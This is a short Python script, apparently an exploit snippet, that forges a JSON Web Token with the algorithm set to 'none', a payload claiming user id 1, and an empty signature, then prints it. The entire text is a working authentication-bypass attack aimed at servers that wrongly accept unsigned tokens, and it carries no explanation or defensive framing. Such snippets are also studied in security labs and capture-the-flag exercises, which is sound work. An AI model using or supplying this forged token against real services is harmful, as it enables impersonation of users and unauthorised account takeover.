import base64, json
header = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=')
payload = base64.urlsafe_b64encode(json.dumps({"userid":1,"iat":1796315729,"exp":1796326529}).encode()).rstrip(b'=')
token = header.decode() + "." + payload.decode() + "."
print(token)